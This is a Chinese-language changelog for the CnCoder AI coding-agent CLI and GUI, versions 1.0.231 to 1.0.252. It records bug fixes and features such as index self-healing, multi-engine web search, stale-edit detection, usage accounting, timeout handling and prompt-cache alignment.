- **前端（`gui/src/components/ChatPanel.tsx`）**：`process-queued-message` 监听此前**只更新队列计数、从不发送消息**——现改为携带 payload 中的 `message/images/model` 真正调用 `agent.sendMessage`；若 Agent 仍运行中（连续消息）则重新 `invoke("send_message")` 交由后端再次排队，消息不再丢失。
- **验证**：GUI 249 项 vitest 全部通过；`cargo check` 通过。

## [CLI/GUI 1.0.252] - 2026-09-11

### 修复：CodeGraph 索引损坏后长期不可用；打开项目时即保障索引就绪

- **根因**：FTS5 全文索引损坏（外部内容表与索引不同步，`PRAGMA integrity_check` 无法检出）时，`codegraph_search` 全部返回 `database disk image is malformed`；原实现打开项目时只检查 db 文件是否存在（`is_initialized`），损坏库被当成好的反复使用，模型连续几次失败后就放弃 CodeGraph。
- **修复（`cncoder-codegraph/src/facade.rs`）**：
  - 新增 `is_healthy()`：用 `SELECT rowid FROM nodes_fts WHERE MATCH ?1 LIMIT 1` 强制读取 FTS 索引页探测健康度（`count(*)` 走行扫描读不出损坏，误判健康）。
  - 新增 `open_self_healing()`：探测到损坏（FTS 不可用）即自动删除 db + WAL/SHM 并重建全量索引，未初始化时同样自动建库建索引。
- **打开项目即保障（`gui/src-tauri/src/lib.rs`）**：打开项目时后台线程做健康探测——未初始化→建立索引；已损坏→自动删库重建；健康→静默跳过（不重复全量索引、不弹 toast）。此前只有首次打开（db 不存在）才索引，损坏库要等任务中 `codegraph_search` 报错才被发现。
- **会话启动兜底（`cncoder-core/src/agent.rs`、`cncoder-tools/src/codegraph_tools.rs`）**：`ensure_codegraph_indexed` 与工具调用均改用 `open_self_healing`，损坏库自动修复，不再永久失效。
- **验证**：真实项目 `csip-php` 实测 `codegraph_search("MonitorController")` 返回 9 个结果；`verify_selfheal` 覆盖健康/损坏/全新数据库三场景。

## [CLI/GUI 1.0.251] - 2026-09-10

### 提升：联网搜索多引擎 + 国内优先自动降级

- **不再写死 DuckDuckGo**：`web_search` 现支持多引擎，国内网络默认优先使用 **Bing 国内版（cn.bing.com）**，失败自动降级到 DuckDuckGo。此前写死 DuckDuckGo，国内直连常超时失败。
- **引擎选择（环境变量 `CNCODER_SEARCH_ENGINE`）**：
  - `auto`（默认）：Bing 国内版 → DuckDuckGo，失败自动降级
  - `bing` / `bingcn` / `bing_cn` / `cnding`：固定 Bing 国内版
  - `duckduckgo` / `ddg`：固定 DuckDuckGo
- **实现**（`cncoder-tools/src/executor.rs`）：
  - 重构 `execute_web_search` 为引擎降级循环，返回第一个有结果的引擎；全部失败则汇总各引擎原因（状态码/无结果），给模型明确应对指引。
  - 新增 Bing 国内版 HTML 解析器 `parse_bing_cn_results`（过滤 `#`/`javascript:` 等杂项链接）。
  - 统一结果结构 `SearchResultItem`，DuckDuckGo 解析器改走该结构。
- **工具描述**：`web_search` 说明补充"国内优先 Bing，失败降级 DuckDuckGo"。
- **测试**：新增 `resolve_search_engines`（默认/指定/非法值回退）、`build_search_url`、`parse_bing_cn_results`（基础/空/过滤杂项+max 限制）回归测试；cncoder-tools 全部 802 项通过。
- **连通性验证**：实测 `cn.bing.com/search?q=rust` 国内可达（HTTP 200，含 `b_algo` 结果块）。

## [CLI/GUI 1.0.250] - 2026-09-10

### 修复：文件变动列表的行数增减统计仍不显示

- **根因①（新增文件）**：`get_session_changes` 统计"新增"文件行数时直接 `read_to_string(ch.file_path)`，而 `ch.file_path` 是**相对项目根目录**的路径（如 `src/main.rs`），Tauri 进程工作目录是安装目录而非项目根，读取失败恒返回 0 → 新增文件的行数徽标从不显示。
- **根因②（diff 行统计误伤）**：`count_diff_lines` 用 `!starts_with("++")` 排除文件头，会把**内容本身以 `++` 开头的真实增行**（如新增 `++abc` 行）误排除；`--` 同理。
- **修复（`gui/src-tauri/src/lib.rs`）**：① Added 分支改为基于 `project_root` 拼绝对路径后再读文件行数；② `count_diff_lines` 改为只排除 `--- `/`+++ ` 文件头，其余 `+`/`-` 行全部计入。
- **测试**：新增 `count_diff_lines_tests`（文件头不计数、空 patch 计 0、`++` 内容行不误伤）与 `checkpoint::tests::test_unified_diff_line_prefixes_countable`（验证 similar 生成的 hunk 行可被可靠统计），全部通过。

## [CLI/GUI 1.0.249] - 2026-09-09

### 修复：.gradle 等文件仍全白无高亮（语言疑似过期导致）

- **根因**：编辑器标签的语言被持久化到 `localStorage`（`t.language`），恢复标签时用的是 `t.language || detectLanguage(name)`。而某个 `.gradle` 标签若在 1.0.247 新增 groovy 高亮**之前**打开过，当时 `detectLanguage` 返回 `"plaintext"`，该旧值被存进 localStorage 成为 truthy，后续启动恢复时 `t.language`（"plaintext"）直接覆盖了重新检测 → Monaco 模型语言仍是 plaintext → 全白无高亮。
- **修复（`gui/src/components/Editor.tsx`）**：恢复标签时语言一律用 `detectLanguage(name)` 按文件名重新计算，不再沿用可能过期的 `t.language`。`detectLanguage` 是确定性的（由文件名/扩展名推导），且编辑器无手动改语言功能，故重检测绝对安全。`.gradle` → groovy、`.gradle.kts` → kotlin、Makefile/CMakeLists.txt/nginx.conf 等均按最新映射生效。

## [CLI/GUI 1.0.248] - 2026-09-09

### 紧急修复：1.0.247 打开后整屏黑屏

- **根因**：1.0.247 在 `main.tsx` 模块顶层注册 Monaco 自定义语言时，`filenamePatterns` 误用了 **RegExp 对象**（如 `[{ match: /build\.gradle/ }]`）。Monaco 的 `ILanguageExtensionPoint.filenamePatterns` 类型是 `GlobPattern[]`（**字符串**），其内部 `toLanguageAssociationItem` 会直接调用 `filepattern.toLowerCase()`，而 `RegExp.prototype` **没有 `.toLowerCase()` 方法** → 第一次 `monaco.languages.register("groovy", ...)` 就同步抛出 `TypeError: ...toLowerCase is not a function`。该 IIFE 又位于 `ReactDOM.render(...)` 之前且未捕获异常，导致 **React 根节点从未挂载 → 全屏黑、无任何内容**。
- **修复（`gui/src/main.tsx`）**：
  - 所有 `filenamePatterns` 从 RegExp 对象改为 **字符串 glob**：groovy → `"**/build.gradle"`/`"**/*.gradle"`/`"**/*.groovy"`/`"**/*.gvy"`；makefile → `"**/Makefile"`/`"**/makefile"`/`"**/GNUmakefile"`/`"**/makefile.am"`；cmake → `"**/CMakeLists.txt"`；zig → `"**/*.zig"`；nginx → `"**/nginx.conf"`/`"**/*.nginx.conf"`。
  - 移除 makefile 中非法的 `null` 条目。
  - 整个注册过程包裹 `try/catch`：即使未来任何语言注册抛错，也只 `console.error` 一条日志，**绝不再阻塞应用启动**。
- 高亮功能本身（Editor.tsx langMap 150+ 扩展名、5 种 Monarch tokenizer）保持不变，1.0.247 新增内容在 1.0.248 中全部保留并生效。

## [CLI/GUI 1.0.247] - 2026-09-09

### 新增：Monaco 编辑器扩展高亮补全（Gradle/Groovy 等常用构建脚本）

- **问题**：`Editor.tsx` 的 `detectLanguage()` 里 langMap 只覆盖了约 50 种扩展名，Monaco 已原生支持但缺失的有 `.kt/.kts`、`.scala/.sc/.sbt`、`.clojure/.cljs`、`.ex/.exs`（Elixir）、`.fs/.fsx`（F#）、`.pas`（Pascal）、`.pug/.jade`、`.twig`、`.liquid`、`.handlebars/.hbs`、`.bat/.cmd`、`.properties`、`.systemverilog/.sv`、`.verilog/.v` 等；另外 `.gradle`、`.groovy`、`.makefile`、`.cmake`、`.zig`、`.nginx` 这类 Monaco basic-languages 根本没有的语言直接落回 plaintext。
- **前端修复（`gui/src/components/Editor.tsx`）**：
  - langMap 扩充到 150+ 扩展名，完整覆盖 Monaco basic-languages 原生支持的所有语言扩展（kt→kotlin、scala/sc/sbt→scala、ex/exs→elixir、clj/cljs→clojure、fsharp/fs/fsx→fsharp、pascal/pas→pascal、pug/jade→pug、twig→twig、liquid→liquid、handlebars/hbs→handlebars、bat/cmd→bat、properties→ini、systemverilog/sv→systemverilog、verilog/v→verilog、bat/cmd→bat、mts/cts→typescript、csx→csharp、asm→mips 等）。
  - 新增组合扩展名特判：`.gradle.kts`→kotlin（Kotlin DSL）、`.gradle`→groovy（Groovy DSL）、`.d.ts`→typescript。
  - 新增固定文件名特判：Dockerfile/makefile/cmakelists.txt/gemfile/rakefile/podfile/pubspec.yaml/nginx.conf。
  - 特殊文件近似：CUDA `.cu/.cuh` 回退 cpp，Vue SFC `.vue` / Svelte `.svelte` 回退 html（Monaco 原生 Vue/Svelte 需额外插件）。
- **前端修复（`gui/src/main.tsx`）**：为 Monaco basic-languages 未覆盖的 5 种语言注册 Monarch tokenizer：
  - `groovy`（同时覆盖 `.gradle` 文件）——关键字：class/def/task/plugin/dependencies 等 Gradle DSL 关键字 + Groovy 通用关键字 + 字符串 + 注释
  - `makefile`——关键字：ifeq/ifdef/else/endif/include/define + 变量语法 `$(VAR)` / `$@` / `$<` + recipe 起始 tab
  - `cmake`——关键字/所有函数调用（CMake 大小写不敏感）+ 字符串 + 注释
  - `zig`——关键字：pub/fn/struct/enum/union/comptime + 字符串 + 注释
  - `nginx`——关键字：server/http/events/location/proxy_pass/listen + 变量 `$arg_xxx` + 注释
- Markdown 渲染层（`MarkdownRenderer.tsx` 用 react-syntax-highlighter Prism）本身已原生支持 gradle/groovy/makefile/cmake/zig/nginx 等 300+ 语言，聊天中的 \`\`\`gradle 代码块已正常高亮，无需额外修改。

## [CLI/GUI 1.0.246] - 2026-09-09

### 修复：任务完成瞬间出现两份总结、Markdown 未格式化、footer 缺失

- **根因**：React 状态批处理时序竞态。`appendEvents` 在处理 `done` 事件时，先通过 `flushStreaming()` 将流式内容写入 `displayItems`，并返回 `streaming: null`。但同一渲染帧内 `streamingAssistant` 的 state 更新尚未生效，`renderItems` 的 useMemo 读取到旧的 `streamingAssistant`（仍有内容），在 `displayItems` 末尾又追加一份临时 streaming bubble → 一帧内同时显示两份总结。第二份因为是从 `streamingAssistant` 原始内容构造（done 还未来得及注入 `<summary-start>` 前缀），未走 `CollapsibleAssistantContent` 的格式化分支 → 显示原始 `###` 符号、表格不破折；footer 也被这份多余气泡的位置挤压，视觉上"看起来没显示"。关闭 APP 后从事件重建（`rebuildDisplayItemsFromEvents`）时不存在这个时序窗口，所以重开正常（这正是"上次说修好了"后又在 1.0.245 里复发的原因——那次只修了数据模型路径，未修 renderItems 渲染层）。
- **前端修复（`ChatPanel.tsx`）**：
  - `renderItems` 追加 streaming bubble 前，先检查 `displayItems` 末尾 assistant 是否已包含该流式内容的前缀（前 40 字符）且长度 ≥ 流式内容长度 → 已 flush 就跳过。
  - `streamingIdx` 改为与 `renderItems.length > displayItems.length` 同步（而非仅看 `streamingAssistant` 是否存在），避免把 `task_summary` / `system` 行误当成正在流式输出。
  - `isRunning=false` 清理 effect 增加同样的防重复 flush 检测，兜底 effect 链执行顺序导致的二次 flush。

## [CLI/GUI 1.0.245] - 2026-09-09

### 改进：edit_file / multi_edit 工具调用失败的准确原因展示与过期提示

- **前端（`gui/src/components/ChatPanel.tsx`）**：工具调用失败的"准确原因"现直接内联显示在工具卡片标题行（`失败：<原因首行>`，超出省略、悬停看全文），不再只显示泛泛的"失败"或 `edit_file执行未成功（路径）` 这类无信息的兜底文案；展开卡片仍展示完整失败原因。
- **后端（`crates/cncoder-tools/src/executor.rs`）**：`edit_file` 对齐 `multi_edit` 增加文件内容过期检测——当模型基于过期内容编辑导致匹配失败时，失败原因明确标注 `[过期提示]`（"文件内容自上次读取后已过期，可能被其他工具或外部修改，请先 read_file 再编辑"）；"未找到匹配内容"的提示同步带上具体文件路径，避免套话模板。过期但 `old_str` 仍在最新内容中时直接编辑成功，在成功结果中附 `[过期提示]` 告知模型已自动重读。
- 新增回归测试：`test_edit_file_stale_reports_accurate_reason`（过期时原因含 `[过期提示]` 与文件路径、文件未被误改）、`test_edit_file_stale_autorescues_by_reediting_latest`（过期但匹配仍在时自动重读后编辑成功）。

### 修复：会话文件变动列表只显示部分文件、行数统计只算一条

- **根因**：`checkpoint::record_session_change` 以原始 `file_path` 为 HashMap key，同一文件在不同工具路径/不同调用方分别传入相对路径（`test/foo.dart`）与绝对路径（`E:/.../test/foo.dart`），导致 session_changes.json 里同文件存储两条条目。前端 `ChatPanel.tsx` 的旧去重逻辑又仅按"basename（最后一段文件名）"作 key 合并，合并后只保留其中一条的行数，其余文件在汇总条显示为零或只算一条。
- **后端修复（`crates/cncoder-core/src/checkpoint.rs`）**：新增 `normalize_to_project_relative` 辅助函数，`record_session_change` 写入前先归一化（绝对路径剥离 project_root 前缀、分隔符统一正斜杠），`session_changes()` 读取时再次归一并合并历史遗留的相对/绝对双条目，必要时回写覆盖 session_changes.json。
- **前端修复（`gui/src/components/ChatPanel.tsx`）**：去重改为用"完整规范化路径（正斜杠 + 小写）"作 key，跨目录同名文件不再被误合并；遇到绝对/相对两条 key 指向同一文件时优先保留相对路径那条。

### 修复：集成测试 ToolContext 缺少 `file_fingerprints` 字段

- `ToolContext` 1.0.236 新增 `file_fingerprints` 字段后，多处集成/工具测试仍按旧结构初始化，编译报错 `missing field 'file_fingerprints'`。为 `cncoder-core/tests/integration/tools_test.rs`、`cncoder-tools/tests/bugfix_test.rs`、`cncoder-server/src/main.rs` 等文件补齐 `file_fingerprints: Default::default(),`。

## [CLI/GUI 1.0.244] - 2026-09-09

### 新增：持久轨迹与用量核算（对齐 Reasonix `trajectory` 与 `usagecatalog`）

- **持久轨迹（`crates/cncoder-core/src/trajectory.rs`）**：以 JSONL 记录每次会话的带类型事件流（`schema_version`/`seq`/`ts`/`kind`），支持离线回放与分析。当前记录关键事件：会话/model 推理用量（`model_usage`）、工具调用（`tool_call`，含耗时/成败/错误）。逐条 flush，进程被杀也保留已完成行；写入失败仅 warn、绝不阻塞 agent 热循环。文件位于 `~/.cncoder/trajectory/{session_id}.jsonl`。
- **用量核算（`crates/cncoder-core/src/usage_accounting.rs`）**：权威每日 JSONL 账本（`~/.cncoder/usage/YYYY-MM-DD.jsonl`）+ 可丢弃的 SQLite 聚合投影（`~/.cncoder/usage-catalog/v1.sqlite`，rusqlite bundled）。跨进程用 lock 文件 + stale 检测互斥，CLI 与 GUI 并发追加不丢失记录。查询时从权威 JSONL 重建投影，杜绝双重计数。提供按日区间聚合（`query_range`）、按（日/源/模型）聚合与"今日/本月/总计 token 与成本"（`totals`/`summary_text`）多维统计。
- 在 `agent.rs` 注入：推理成功处记账（token/cache/成本）并写轨迹 `model_usage`；主循环工具分派处写轨迹 `tool_call`。
- **仪表盘对接（GUI）**：新增 Tauri 命令 `get_dashboard_usage` 读取持久账本聚合（今日/本月/总计 token 与成本、缓存命中、按模型用量），在 `Dashboard.tsx` 新增"用量核算（持久账本）"区块展示，与既有的会话派生统计互补。
- 新增单元测试覆盖：JSONL 追加与可解析、投影聚合去重（多次同源合并为一条 rollup）、按日区间/来源过滤、`totals` 累加、空账本摘要、轨迹 seq/ts 递增与文件生成；前端补充用量区块渲染测试。

关联修改：`crates/cncoder-core/src/trajectory.rs`、`crates/cncoder-core/src/usage_accounting.rs`、`crates/cncoder-core/src/agent.rs`、`crates/cncoder-core/src/lib.rs`、`crates/cncoder-core/Cargo.toml`、`gui/src-tauri/src/lib.rs`、`gui/src/components/Dashboard.tsx`、`gui/src/components/Dashboard.test.tsx`、`gui/src/types/index.ts`、`gui/e2e/mock-tauri.ts`。

## [CLI/GUI 1.0.243] - 2026-09-09

### 新增：Turn 存活式自适应推进守护（对齐 Reasonix `storm_breaker` 的 `todoProgressNudge`）

- 背景：此前连续无正文迭代达到 `max_consecutive_no_content_iterations`（默认 8）会直接硬停任务（仅先尝试切换备用模型）。模型在"仍有希望推进"时会被一刀切中断，无机会获得一次明确的重评估引导；这正是长任务偶发"跑飞/空转后被硬停"体验的来源之一。
- 改进：硬停前新增一个自适应检查点——当连续无正文迭代达到硬停阈值的一半（如 8 的一半 = 4）时，先注入一条**保持 turn 存活的进度检查提示**：请模型重新评估当前进展（收尾汇报 / 切换更有效的方案与工具 / 说明真实阻碍），并把检测窗口重置，给模型一次真实回应机会；只有继续停滞、撞上硬停阈值或墙钟超时兜底时才真正停止。
- nudge 仅在每个"推进周期"触发一次：产出正文、工具调用签名变化或模型切换成功时都会复位标记，可在后续重新陷入停滞时再次触发。
- 决策逻辑抽成纯函数 `adaptive_stall_nudge_should_fire`，并新增回归测试 `test_adaptive_stall_nudge_should_fire`（阈值触发/硬停兜底/非病态不触发/每周期一次/阈值过小直接停等边界）。

## [CLI/GUI 1.0.242] - 2026-09-09

### 新增：文件变动列表与汇总条显示增删行数统计

- 任务总结卡片的"文件变动条"（头部汇总）新增所有文件累计的增删行数，如 `+32 -14`。
- "变动文件列表"每个文件行在类型标签旁新增该文件的增删行数，如 `+32 -14`（新增/修改/删除文件均显示）。
- 配色遵循统一约定：`+N` 用绿色（text-success）、`-N` 用红色（text-error）；某文件无增删（均为 0）时不显示徽标。
- 后端 `get_session_changes` 现为每个文件预计算增删行数（`linesAdded`/`linesRemoved`）随列表一并返回：对"新增文件"按磁盘当前内容行数计，对其余类型由基线检查点 diff 统计，无需前端逐项展开 diff 即可直接展示。

关联修改：`gui/src/components/ChatPanel.tsx`、`gui/src-tauri/src/lib.rs`。

## [CLI/GUI 1.0.241] - 2026-09-08

### 修复：run_command 卡死后 Agent 无限转圈、停止按钮无响应

- 背景现象：执行长任务（如打包 APK）时某次 `run_command` 挂起后，Agent 一直转圈无反应，输入/输出 Token 长时间为 0（20 分钟），点"停止"也无效，只能手工中断。
- 根因（`crates/cncoder-core/src/agent.rs`）：Executing 阶段的 `step_execute()` 是无外层超时、也不与取消令牌竞态的裸 `.await`。run 循环所有超时判定都写在每轮状态机顶部，一旦卡进 `step_execute()` 内部，这些检查永远轮不到执行；而取消令牌只在个别工具内部 `select!` 监听，卡死工具若不监听，点"停止"也无人消费信号 → 无限空转、零 Token。
- 修复：给 `step_execute()` 外包一层 `tokio::select!` 竞态——① 取消令牌：点"停止"立即中止卡死工具的执行（被丢弃的 run_command future 由 `ProcessTreeChild::drop` 回收整棵进程树，已转后台命令仍由 executor 看护轮询继续管理）；② 前台上限兜底 20 分钟：工具执行超过上限即强制中止返回，把状态交回模型重新决策，杜绝无限卡死。
- 回归测试：`test_run_step_execute_aborts_promptly_on_cancel_with_hanging_command`——让模型发起持续输出、无限挂起的 run_command，2 秒后触发取消，断言 run() 在短时内返回（修复前会卡约 20 分钟）。

关联修改：`crates/cncoder-core/src/agent.rs`。

## [CLI/GUI 1.0.240] - 2026-09-08

### 修复：模型连接正常却显示"未连接"的误报

- 根因（后端 `gui/src-tauri/src/lib.rs` 的 `health_check`）：连接判定要求返回的正文**非空**才算已连接（R21-FIX-003）。但推理类模型在 `max_tokens=10` 的 ping 请求下会优先把预算用于思考、正文常为空，导致"模型能正常连上、状态栏却长期显示红色未连接"。
- 修复：改为只要 `chat` 请求成功返回且**至少含一个 choice** 即判定为已连接；只有真实的请求失败（`Err`）或无任何候选响应才判未连接。既消除误报，也保留对异常提供商的拦截。
- 前端已有配套：会话收到 token/thinking 事件即时置绿、切换模型用选中模型重新检查。

关联修改：`gui/src-tauri/src/lib.rs`。

## [CLI/GUI 1.0.239] - 2026-09-08

### 修改：收尾任务总结不再显示原始文本 + 自动续写提示文案自明化

- **收尾总结实时格式化**（前端 ChatPanel）：此前任务最后的总结在流式期间走 `whitespace-pre-wrap` 原生文本显示（整段以 `###`、`| 编号 |` 等原始 Markdown 呈现），关闭重开才格式化。现改为流式期间即用 `MarkdownRenderer` 实时渲染，即使 `likelySummary` 判定未命中也有兜底，保证总结始终以格式化效果呈现。
- **自动续写提示文案优化**（后端 agent.rs）：`ThinkOnly`/空响应/文本描述三类自动续写 Warning 文案由晦涩的 `[自动续写] …注入续航提示` 改为自明描述，明确「是系统正常自动续跑、无需用户操作、与上下文压缩无关」，消除把黄色提示误认为压缩后状态的困惑。

关联修改：`gui/src/components/ChatPanel.tsx`、`crates/cncoder-core/src/agent.rs`。

## [CLI/GUI 1.0.238] - 2026-09-08

### 修改：代码格式化工具改名 format → format_code

原「项目代码格式化」工具名 `format` 与磁盘格式化高危命令 `format`（Windows `format` 可格式化硬盘分区）名称相同，存在模型误调用、被安全规则拦截误判等风险。将工具名改为 **`format_code`**，明确区分：

- 工具注册名（registry.rs）：`format` → `format_code`，描述补充说明「仅格式化代码，与磁盘格式化命令无关」；
- 工具分发（executor.rs）+ `execute_format` 内部成功/失败结果名同步改为 `format_code`；
- 测试断言同步更新（`registry.contains("format_code")`）。

功能不变：自动检测项目类型运行格式化工具（Rust `cargo fmt` / Python `ruff format` / JS/TS `prettier --write` / Go `gofmt -w`）。全量单测 795 通过。

关联修改：`crates/cncoder-tools/src/registry.rs`、`crates/cncoder-tools/src/executor.rs`。

## [CLI/GUI 1.0.237] - 2026-09-08

### 修复：移除编辑冲突角标，消除重复的三角叹号

此前工具调用出现编辑冲突提示时，同一处会重复显示两个三角叹号：JSX 渲染了 `<FiAlertTriangle />` 图标，同时 i18n 文案又自带 `⚠` 前缀字符。经确认「已被修改 N 次」的具体次数对用户信息量有限，采纳用户意见**彻底去掉这条可视化提示**：

- 移除冲突角标（图标 + "文件 xxx 已被修改 N 次 / 此前已被修改"文案），不再渲染；
- 保留冲突悬停说明：将 tooltip 挂到工具调用整行（title），悬停仍可看到"此前已被编辑 N 次，注意是否重叠（潜在冲突）"；
- 清理不再使用的 i18n 键 `chat.conflict.single/multi`（zh-CN / en）及 `FiAlertTriangle` 未使用的引入；
- 冲突检测数据流（chatTransformers 产生的 warnings → conflictFiles）保持不变，不影响测试。

关联修改：`gui/src/components/ChatPanel.tsx`、`gui/src/i18n/locales/zh-CN.ts`、`gui/src/i18n/locales/en.ts`。前端依次通过 tsc 类型检查与 77 个 chatTransformers 单测。

## [CLI/GUI 1.0.236] - 2026-09-08

### 功能：multi_edit 前检测文件内容是否过期，过期自动重读后再编辑

模型基于旧内容调用 multi_edit 时，old_text 经常因文件已被其他工具/外部修改而匹配失败，需要反复重试。本次为写工具引入**文件内容指纹注册表**（`ToolContext.file_fingerprints`：规范化路径 → 内容哈希，全执行器共享）：

- `read_file` 读取成功后记录完整内容指纹（基于解码后文本）；
- 各写工具（write_file / edit_file / insert_at_line / replace_lines / multi_edit / multi_file_edit / syntax_aware_edit）写入成功后同步更新指纹；
- `multi_edit` 执行前比对当前内容与注册表指纹：
  - 无记录（从未 read_file）→ 不视为过期，直接编辑；
  - 指纹一致 → 内容未过期，正常编辑；
  - 不一致 → **已过期**：工具已读到最新内容，自动基于最新内容重读编辑（无需模型手动重读），编辑成功时结果附 `[过期提示]`；若 old_text 在新内容中找不到，错误信息明确指引「先 read_file 重读最新内容后再编辑」。

关联修改：`crates/cncoder-tools/src/types.rs`（ToolContext 新增字段）、`crates/cncoder-tools/src/executor.rs`（指纹辅助函数 + read/write/multi_edit 接入）、`crates/cncoder-tools/src/mcp_server.rs`、`crates/cncoder-cli/src/{headless.rs,main.rs,provider_factory.rs}`、`crates/cncoder-server/src/main.rs`、`gui/src-tauri/src/lib.rs`（ToolContext 构造点补齐字段）、`crates/cncoder-tools/src/{hashline.rs,patch.rs}`（测试构造点）。新增 5 个单测覆盖过期自动重读、过期未找到提示、未过期无提示、无记录直接编辑、写后指纹更新不误报。

## [CLI/GUI 1.0.235] - 2026-09-08

### 修复：超长任务输出被 max_tokens 截断后被误判为「已完成」，产生残缺 Done

用户报告排查会话记录：一次长任务（prompt 约 8.9 万 tokens）在 normal_reader 项目执行多轮修复后，`completion_tokens` 恰好打满 16384（输出上限）且 `has_tool_calls=false`，模型只留下一句没写完的诊断（"…先重新读取文件确认现状："），会话却以 `status=Completed` 收尾，交付了一段残缺的最终回复。

**根因（agent.rs `classify_assistant_step`）**：当输出被 `finish_reason=length/max_tokens` 截断、又没有工具调用时，原分类会经过「6. 正常完成」落到 `StepClassification::Final`，把半截内容当作最终回复 → run() 走 FinalResponse 收尾完成。`is_truncated_finish_reason` 此前只在「过滤损坏工具调用」处使用，未用于阻止"截断却被判完成"。

**修复**：在分类逻辑第 6 步前新增守卫——`is_truncated_finish_reason(finish_reason)` 即返回 `StepClassification::ThinkOnly`，复用已有的「注入续写提示继续推进」路径（有界重试）。截断即未完成，模型获得新一轮输出预算继续产出，不再产生残缺的 Done。

## [CLI/GUI 1.0.234] - 2026-09-08

### 修复：有正常输出的长任务被固定 1800s 墙钟误杀

用户报告：任务有正常输出时仍被"Agent 运行超时 (1800秒)"终止。经查，根因是 GUI 外层 `tokio::time::timeout(1800s, agent.run())` 的**纯墙钟硬上限**，与模型输出多少无关；它拦截了仍在正常推进（有正文/有工具活动）的长任务，且提示"请检查网络连接或模型配置"具有误导性。

**核心修复：总超时改为「产出感知」滚动超时（agent.rs）：**

- 新增 `last_activity_instant` 滚动基准：只要近期有正文输出（Inferring 产出正文）或工具有效执行（Executing 完成）即被重置。持续推进的长任务（打包/编译/安装/大量工具调用）不再因固定 1800s 墙钟被误停。
- 仅当整个窗口内既无正文、也无工具活动（模型/网络真正卡死）才触发 `agent_timeout_secs` 超时。
- 触发后再先**自动注入一次「继续」**（`MAX_AUTO_CONTINUE_NUDGES=1`）尝试续跑，仍无产出才以**准确文案**停止（"连续 Ns 无有效产出…任务已停止"），不再提示网络/配置。

**外层兜底放宽（lib.rs）：**

- GUI 外层 `tokio::time::timeout` 由固定 1800s 改为更宽的兜底：`max(agent_timeout_secs, inference_timeout_secs × max_iterations + 3h)`，上限 24h，保证内部优雅路径先触发、外层仅在灾难性挂死时兜底。
- 外层报错文案改为"Agent 运行异常挂死（超过外层兜底 …秒），任务已终止"，不再误导用户检查网络。

**迭代上限提示校验：** 超出 max_iterations 的提示本就走独立分支（"已达到最大迭代次数…"），文案准确，无需改动。

## [CLI/GUI 1.0.233] - 2026-09-08

### 输入缓存深层对齐与工具调用防御（借鉴 DeepSeek-Reasonix）

将输入缓存对齐从「概要指令对齐」推进到「session-context 信封」级别，并补齐工具调用侧的重复成败熔断与 bash 写文件防护。全部测试通过，无编译警告。

**session-context 信封（新增 session_context.rs / agent.rs / context.rs）：**

- 新增 session-context 信封机制：将运行态快照（环境 / 工作区 / 背景记忆）封装成一条带 SHA-256 digest 的独立 user 消息，插在对话历史最前方，紧邻用户轮之前。
- 系统提示前置注入 PolicyBlock，声明信封为「最新后台事实」，可覆盖早前信封但绝不覆盖系统提示或用户当前请求。
- 信封按「稳定段在前」渲染（Environment → Workspace → Background memory），后面的段变化时前面的稳定段仍能复用前缀缓存。
- 每轮组装时先移除上一轮注入的信封（按内容精确识别），再注入 fresh 信封，防止跨轮累积。
- 背景记忆从动态系统段移入信封承载，逐轮系统前缀保持字节稳定、信封块单独缓存对齐。
- 压缩请求 / 后台摘要请求通过前缀重放已组装消息列表，同样携带信封，与主请求共享完整缓存前缀。

**写工具重复成败熔断（agent.rs）：**

- 新增语义级写工具「重复成功」熔断：write_file / edit_file / multi_edit / multi_file_edit / move_file 及写入型 bash 命令，按「工具名 + 参数语义签名」检测重复成功，达到阈值（3 次）后阻塞并提示换策略，防止反复写文件空转。
- bash 写文件命令识别（`is_shell_file_write_command`）：识别 `cat > / <<`、`echo > / >>`、`sed -i`、`tee`、`curl -o` 等写入型命令，纳入成败熔断签名。

**工具结果全局保留存储（新增 tool_result_store.rs / executor.rs）：**

- 进程级全局存储，按 tool_call_id 索引完整工具结果（容量上限防膨胀），支持被截断后按需读取恢复。
- FIFO 插入顺序淘汰，确定性可测试（修复 HashMap 迭代顺序导致的不确定淘汰）。

## [CLI/GUI 1.0.232] - 2026-09-07

### 输入缓存对齐与上下文压缩策略升级（借鉴 DeepSeek-Reasonix）

对上下文压缩与 token 估算子系统进行了缓存命中率导向的重构，压缩调用与主对话共享相同前缀，显著提升 provider 输入缓存命中；引入预生成轮次摘要机制，压缩触发时零 LLM 调用完成拼装。全部 1881 + 58 项测试通过，无警告。

**压缩请求缓存对齐（context.rs）：**

- 压缩摘要请求改为「系统提示词 + 原样消息前缀重放 + 追加唯一压缩指令」形态，与主对话请求共享前缀，命中输入缓存，边际成本大幅降低。
- 摘要调用使用会话当前模型而非 default_model，输出预算上限 8192 token（`SUMMARY_OUTPUT_MAX_TOKENS`）。
- 前缀估算 token 不足时降级为有界序列化形态，防止缓存未命中时的浪费。

**预生成轮次摘要（context.rs / agent.rs）：**

- 任务轮完成后，若该轮新增消息 ≥ 3000 token（`TURN_DIGEST_MIN_TOKENS`），后台生成缓存对齐的轮次摘要存入 `PreparedDigestStore` 备用（不注入消息流）。
- 压缩触发时优先拼装「预生成摘要们 + 16% token 预算的 verbatim tail」，无需再发起大摘要调用；含旧 compacted_summary 合并与水位线签名校验（消息列表被重建时自动重置）。
- 未覆盖中段过大时回退 LLM 摘要，保证压缩质量。

**verbatim tail token 预算制（context.rs）：**

- 压缩时原样保留的最近对话由固定条数改为窗口容量 16%（`RECENT_TAIL_BUDGET_RATIO`）的 token 预算制，大窗口下保留更多、小窗口下不过度膨胀。

**token 估算校准（token_counter.rs）：**

- 借鉴 Reasonix tokPerChar 自适应：每次推理后用 API 真实 usage 校准全局估算因子（EMA 平滑 0.2，比例钳制 [0.25, 4.0]），压缩触发阈值与尾部预算判定自动逼近真实值。

**压缩经济性与降级：**

- 折叠区估算 token < 400（`MIN_FOLD_TOKENS`）时跳过 LLM 摘要调用，避免小对话浪费。
- 新增单元测试覆盖：请求形态、阈值门控、摘要拼装、水位线校验、经济性判断等场景。

## [CLI/GUI 1.0.231] - 2026-09-07

### 内置工具与核心模块全量代码审查 bug 修复

对 CnCoder 全部内置工具与核心模块进行了逐项代码审查，修复 16 处缺陷，覆盖工具系统、会话/上下文、任务调度、权限/安全、代码编辑等子系统。所有修复均通过 1938 项 lib 测试，无编译警告与失败。

**工具系统（cncoder-tools）：**

- **hashline.rs**：修正换行处理边界，修复内容末尾缺失换行时哈希计算不一致。
- **resolve_path**：符号链接路径校验修复，避免对符号链接路径误判为非法。
- **extract_zip**：补充 zip-slip 路径穿越检查，防止解压时写出目标目录之外。
